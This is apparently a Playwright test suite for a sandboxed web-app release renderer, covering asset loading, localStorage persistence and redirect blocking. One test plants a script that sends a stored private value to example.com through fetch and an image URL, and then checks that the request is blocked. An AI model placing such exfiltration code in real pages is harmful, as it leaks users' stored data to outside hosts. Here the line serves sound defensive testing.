import {test} from "node:test";
import assert from "node:assert/strict";
import {chromium} from "playwright-core";
import {useRelease,fetchReleaseAsset} from "./interaction.mjs";

const slug="fixture-garden",release="a".repeat(40);
const html='<h1>Garden notes</h1><form><label>Note <input name="note" required></label><button>Save</button></form><ul id="notes"></ul><script src="script.js"></script>';
const script=`const ul=document.querySelector("ul");const draw=()=>{ul.replaceChildren(...JSON.parse(localStorage.notes||"[]").map(note=>{const li=document.createElement("li");li.textContent=note;return li}));};draw();document.querySelector("form").onsubmit=e=>{e.preventDefault();const notes=JSON.parse(localStorage.notes||"[]");notes.push(document.querySelector("input").value);localStorage.notes=JSON.stringify(notes);draw()};`;
const req=(extra={})=>({slug,release,steps:[],expected:[],storage:{},...extra});
test("render broken release, observe missing script, use repaired release, persist note in fresh browser context",async t=>{
 const browser=await chromium.launch({executablePath:process.env.CHROMIUM_PATH||undefined,headless:true,args:["--no-sandbox"]});t.after(()=>browser.close());
 const broken=await useRelease(browser,req(),async(_s,_r,p)=>p==="index.html"?html:p==="app.js"?script:null);
 assert.ok(broken.errors.some(e=>e.includes("Missing release asset: script.js")),JSON.stringify(broken));
 assert.equal(broken.completed,0);
 const read=async(_s,_r,p)=>p==="index.html"?html.replace("script.js","app.js"):p==="app.js"?script:null;
 const fixed=await useRelease(browser,req({release:"b".repeat(40)}),read);
 assert.ok(!fixed.errors.some(e=>e.includes("Missing release asset")),JSON.stringify(fixed));
 const field=fixed.controls.find(c=>c.tag==="input"),button=fixed.controls.find(c=>c.tag==="button");
 assert.ok(field&&button,JSON.stringify(fixed));assert.equal(field.required,true);assert.equal(field.hasValue,false);
 // Unsaved fields cannot span calls: only the storage object carries over.
 const unsaved=await useRelease(browser,req({release:"b".repeat(40),expected:fixed.controls,
  steps:[{op:"fill",target:field.target,value:"Unsaved"}]}),read);
 assert.equal(unsaved.controls.find(c=>c.target===field.target).hasValue,true);
 assert.deepEqual(unsaved.storage,{});
 const fresh=await useRelease(browser,req({release:"b".repeat(40),storage:unsaved.storage}),read);
 assert.equal(fresh.controls.find(c=>c.target===field.target).hasValue,false);
 const used=await useRelease(browser,req({release:"b".repeat(40),expected:fixed.controls,steps:[{op:"fill",target:field.target,value:"Amber tree observed"},{op:"click",target:button.target}]}),read);
 assert.equal(used.completed,2,JSON.stringify(used));assert.match(used.text,/Amber tree observed/);assert.match(used.storage.notes,/Amber tree observed/);
 const reopened=await useRelease(browser,req({release:"b".repeat(40),storage:used.storage}),read);
 assert.match(reopened.text,/Amber tree observed/);
 const other=await useRelease(browser,req({slug:"other-project"}),read);assert.doesNotMatch(other.text,/Amber tree observed/);
 const stale=await useRelease(browser,req({expected:fixed.controls,steps:[{op:"click",target:button.target}]}),async(_s,_r,p)=>p==="index.html"?html.replace("Save","Delete"):null);
 assert.equal(stale.completed,0);assert.ok(stale.errors.some(x=>x.includes("control changed")));
});
test("rendered code cannot request third-party URLs or write network data",async t=>{
 const browser=await chromium.launch({executablePath:process.env.CHROMIUM_PATH||undefined,headless:true,args:["--no-sandbox"]});t.after(()=>browser.close());
 const paths=[];
 const result=await useRelease(browser,req({storage:{privateValue:"private"}}),async(s,r,p)=>{
  paths.push([s,r,p]);return p==="index.html"?'<h1>Safe</h1><img src="https://example.com/exfil"><script>fetch("https://example.com/"+localStorage.privateValue).catch(()=>{});fetch("/other-site/index.html").catch(()=>{});</script>':null;
 });
 assert.deepEqual(paths,[[slug,release,"index.html"]]);assert.match(result.text,/Safe/);assert.ok(result.errors.length>0);
});

test("Worker-compatible manual redirects cannot fetch a different release or host",async t=>{
 let calls=0;
 t.mock.method(globalThis,"fetch",async(url,options)=>{
  calls++;assert.equal(options.redirect,"manual");assert.equal(url,"https://raw.githubusercontent.com/hello-nimo/"+slug+"/"+release+"/index.html");
  return new Response("",{status:302,headers:{Location:"https://example.com/"}});
 });
 assert.equal(await fetchReleaseAsset(slug,release,"index.html"),null);assert.equal(calls,1);
 assert.equal(await fetchReleaseAsset(slug,release,"../index.html"),null);assert.equal(calls,1);
});

test("Nimo's exact Field Log release saves one observation in five controls and restores it",async t=>{
 const {readFile}=await import("node:fs/promises");
 const release="a8aa9a2d392f158226538a0faf33fe589267f82d";
 const base={slug:"pollinator-field-log",release,steps:[],expected:[],storage:{}};
 const read=async(_s,_r,p)=>readFile(new URL("./fixtures/pollinator-field-log/"+p,import.meta.url),"utf8").catch(()=>null);
 const browser=await chromium.launch({executablePath:process.env.CHROMIUM_PATH||undefined,headless:true,args:["--no-sandbox"]});t.after(()=>browser.close());
 const opened=await useRelease(browser,base,read);
 assert.deepEqual(opened.errors,[]);
 const control=label=>{const c=opened.controls.find(c=>c.label===label);assert.ok(c,label);return c;};
 assert.equal(control("Patch").required,true);assert.equal(control("Patch").hasValue,false);
 assert.equal(control("Minutes observed").required,true);assert.equal(control("Minutes observed").hasValue,true);
 const used=await useRelease(browser,{...base,expected:opened.controls,steps:[
  {op:"fill",target:control("Patch").target,value:"SYNTHETIC TEST PATCH"},
  {op:"fill",target:control("Date").target,value:"2026-12-27"},
  {op:"fill",target:control("Start time").target,value:"08:00"},
  {op:"fill",target:control("Visits seen").target,value:"3"},
  {op:"click",target:control("Add note on this device").target}
 ]},read);
 assert.equal(used.completed,5,JSON.stringify(used));assert.deepEqual(used.errors,[]);
 const rows=JSON.parse(used.storage["pollinator-field-log-v1"]);
 assert.equal(rows.length,1);assert.equal(rows[0].patch,"SYNTHETIC TEST PATCH");assert.equal(rows[0].visits,"3");
 const reopened=await useRelease(browser,{...base,storage:used.storage},read);
 assert.deepEqual(reopened.storage,used.storage);assert.match(reopened.text,/SYNTHETIC TEST PATCH/);
});
